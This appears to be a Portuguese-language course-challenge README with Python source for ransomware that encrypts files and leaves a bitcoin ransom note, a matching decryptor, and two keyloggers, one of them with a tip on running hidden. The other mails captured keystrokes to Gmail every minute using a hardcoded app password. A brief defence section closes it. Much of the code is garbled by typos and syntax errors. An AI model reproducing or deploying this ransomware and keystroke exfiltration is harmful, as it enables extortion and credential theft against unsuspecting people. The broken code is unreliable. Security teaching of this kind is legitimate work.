# Desafio-DIO-Ransomware-e-Keylogger.
## Desafio da DIO em parceria com Santander em python aplicando conhecimentos aprendidos em aulas, num ambiente controlado. Aplicando os conhecimentos de Ransomware e Keylogger.

# Ransomware
## #Carregando as bibliotecas 
from cryptografy.fernet import Fernet
importe os

## #1.Gerar uma chave de criptografia e salvar
def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

## #2. Carregar a chave salva
def carregar_chave():
    return open("chave.key", "rb").read()

## #3. Criptografar um unico arquivo
def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
        with open(arquivo, "wb") as file:
            file.write(dados_encriptados)

## #4. Encontrar arquivos para criptografar
def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endwith(".key"):
                lista.append(caminho)
    return lista

## #5. Mensagem de resgate
def criar_mensagem_resgate():
    with open("LEIA ISSO.txt, "w") as f:
        f.write("Seus arquivos foram criptografados!\n")
        f.write("Envia 1 bitcoin para o endereço x e envie o comprovante!\n")
        f.write("Depois disso enviaremos a chave para você recuperar seus dados\n")

## #6. Execução principal
def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("teste_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
        criar_mensagem_resgate()
        print("Ransoware executado! Arquivos criptografados!")
        
## ##Bloco que vai garantir que toda função main seja executada quando script for rodado
if __name__=="__main__":
    main()

# #Discriptografando

## #Carregando bibliotecas
from cryptografy.fernet import Fernet
importe os

## #Carrefgar a chave
def carregar_chave():
    return open("chave.key" , "rb").read()

## #Discriptografar arquivos
def descriptografar_arquivo(arquivo,chave):
    with open(arquivo, "rb") as file:
        dados= file.read()
        dados_descriptografados = f.descrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_descriptografados) 

## #Encontrar os arquivos
def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endwith(".key"):
                lista.append(caminho)
    return lista

## #Essa é função principal, que vai definir a ordem de todo codigo, 1° ela vai carregar a chave; depois vai chamar encontrar arquivos, depois disciptografa e por fim uma mensagem de finalização
    def main()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("teste_files")
    for arquivo in arquivos:
        descriptografar_arquivo(arquivo, chave)
        print("Arquivos restaurados com sucesso")

## #Bloco que vai garantir que toda função main seja executada quando script for rodado
    if __name == "__main__":
        main()

# Keylogger

## Importando biblioteca que permite que nós monitoremos o teclado em tempo real
from pynput import keyboard

## #Comando ignorar para listar teclas que não queremos gravar em nosso log
IGNORAR = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd

}

## #Essa função abaixo será chamada toda vez que uma tecla for pressionada
def on_press(key):
    try:
        #Se for uma tecla "normal" (letra, número, símbolo)
        with open("log.txt", "a", encoding="utf-8") as f:
            f.write(key.char) 

    except AttributeError:
        with open("log.txt", "a", encoding="utf-8") as f:
            if key == keyboard.Key.space:
                f.write(" ")
            elif key == keyboard.Key.enter:
                f.write("\n")
            elif key == keyboard.Key.tab:
                f.write("\t")
            elif key == keyboard.Key.backspace:
                f.write(" ")
            elif key == keyboard.Key.esc:
                f.write(" [ESC] ")
            elif key in IGNORAR:
                pass
            else:
                f.write(f"[{key}]")
## #Parte que inicia nosso código a cada tecla pressionada               
with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
## #Essa última linha mantém ele rodando no terminal ate que seja interrompido manualmente.

# #Para ele funcionar em segundo plano, sem ser detectado, no terminal devemos realizar o comando abaixo:
# #ren. .\keylogger.py .\keylogger.pyw (Irá renomear o arquivo e mesmo fechando o terminal ele vai continuar capturando tudo!)


# Keylogger E-mail

### Antes do código, necessitamos realizar algumas configurações e criação de e-mail:
### Enviando dados capturados remotamente para o atacante:

### 1- Criar uma conta nova de email para testes (não pode ser conta pessoal
### 2- Ativar verificação em 2 etapas
### 3- Fazer a configuração das palavras de aplicativos acessando o link: https://myacconunt.google.com/apppasswords. Criar senha exclusiva para o aplicativo python. Iremos usar, nesse repositório a informada no curso só a nível de exemplo.

## #no terminal instalar a biblioteca: pip install secure-smtplib

## #Carregar as bibliotecas instaladas anteriormente
from pynput import keyboard #CApturar as teclas
import smtplib #Enviar o e-mail
from email.mime.text import MIMEText #Formatar o conteudo como mensagem de texto
from thereading import Timer #Agendar o envio de tempos em tempos

log = ""

## #CONFIGURAÇÔES DE E-MAIL
EMAIL_ORIGEM = "demokeylogger0@gmail.com"
EMAIL_DESTINO = "demokeylogger0@gmail.com" #pode ser um email diferente
SENHA_EMAIL = "wxee vdxg lkws lbyi"

## #Função enviar e-mail
def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['SUBJECT'] = "Dados capturados pelo keylogger"
        msg['FROM'] = EMAIL_ORIGEM
        msg['To'] = EMAIL_DESTINO
        try:
            server = smtplib.SMTP("smtp.gmail.com", 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()
        except Exception as e:
                print("Erro ao enviar", e)

    log = ""

  ## #Agendar o envio a cada 60 segundos
    Timer(60, enviar_email).start()

## #Tratando teclas especiais para serem ignoradas        
def on_press(key):
    global log
    try:
        log+= key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif keyboard.Key.backspace:
            log += "[<]"
        else: 
            pass #Ignorar control, shift, etc...

## #Inicia o keylogger e o envio automatico
with keyboard.listener(on_press=on_press) as listener
    enviar_email()
    listener.join()

## #No terminal: python .\keylogger_email.py

# COMO PODEMOS NOS PROTEGER?

## 1- Manter os antivírus e firewalls sempre atualizados
### 1.1 antivírus: Além de usar uma lista de arquivos maliciosos ele vai analisar o comportamento dos programas, detectar padrões de ataque
### 1.2 firewalls: de sistema e de rede, vão controlar o trafego que entra e sai da máquina. Ele bem configurado, bloquearia as conexões SMTP suspeitas vindas de um processo desconhecido.

## 2- Monitoramento de comportamento dos aplicativos

## 3- Engenharia Social - Consciência do usuário: cuidados com anexos e links, os malwares vem disfarçados para acessar as informações dos usuários com PDFs falsos, e-mails com títulos chamativos e etc. 

## 4- Usar ambientes isolados para testes, como nas aulas.

#A melhor defesa é o nosso conhecimento.
